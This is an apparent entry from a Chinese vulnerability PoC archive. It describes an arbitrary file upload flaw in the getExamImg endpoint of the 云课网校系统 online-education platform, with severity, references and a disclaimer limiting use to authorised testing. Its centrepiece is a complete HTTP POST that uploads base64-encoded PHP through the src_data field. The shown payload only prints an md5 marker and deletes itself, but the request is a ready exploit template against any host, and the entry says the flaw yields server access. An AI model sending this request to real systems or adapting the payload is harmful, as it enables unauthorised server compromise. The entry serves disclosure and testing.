---
title: 云课网校系统 getExamImg存在任意文件上传漏洞
cve: ''
severity: 高危
type: 任意文件上传
vendor: ''
product: 云课网校系统
published: '2025-06-18'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9411.html
biupoc_url: https://poc.biu.life/ti/w0KO1tSkav72Zf6r7nHxpOu__0qY_ANXwDVNlsBNSexUOF9DJOUX-7wyCO6wXdJa-j9aLFAcFCgz7fiJjfCtWP1obAtqZGOuQr5nsVv_jc4ONLljWzs
references:
- https://ddpoc.com/DVB-2025-9411.html
- https://cn-sec.com/archives/4203851.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://www.tutusec.com/2149.html
- https://www.gm7.org/archives/32778
- https://mvip.tophant.com/detail/1816025259300753408
- https://www.secevery.com/toBugInfo?id=1816377311482781698
- https://ddpoc.com/DVB-2024-6594.html
---

# 云课网校系统 getExamImg存在任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/w0KO1tSkav72Zf6r7nHxpOu__0qY_ANXwDVNlsBNSexUOF9DJOUX-7wyCO6wXdJa-j9aLFAcFCgz7fiJjfCtWP1obAtqZGOuQr5nsVv_jc4ONLljWzs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件上传
- **影响产品**：云课网校系统
- **收录日期**：2025-06-18
- **PoC 状态**：Public

## 描述

云课网校系统是一款开源在线教育网站平台，主要用于在线点播、在线直播、题库等功能，非常适合于个人和小型机构创建自己的在线教育网站。云课网校系统getExamImg 存在任意文件上传漏洞，攻击者可通过该漏洞获取服务器权限。

## PoC

```http
POST /index/Exam/getExamImg HTTP/1.1
Host: 
Accept-Encoding: gzip, deflate
Connection: keep-alive
Content-Length: 95
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_14_3) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/12.0.3 Safari/605.1.15

src_data=data:image/php;base64,PD9waHAgZWNobyBtZDUoIkRWVUNlTVpHIik7dW5saW5rKF9fRklMRV9fKTs/Pg==
```

独立文件：[`pocs/2025/2025_云课网校系统-getexamimg存在任意文件上传漏洞.http`](../../pocs/2025/2025_云课网校系统-getexamimg存在任意文件上传漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-9411.html
- https://ddpoc.com/DVB-2025-9411.html
- https://cn-sec.com/archives/4203851.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://www.tutusec.com/2149.html
- https://www.gm7.org/archives/32778
- https://mvip.tophant.com/detail/1816025259300753408
- https://www.secevery.com/toBugInfo?id=1816377311482781698
- https://ddpoc.com/DVB-2024-6594.html
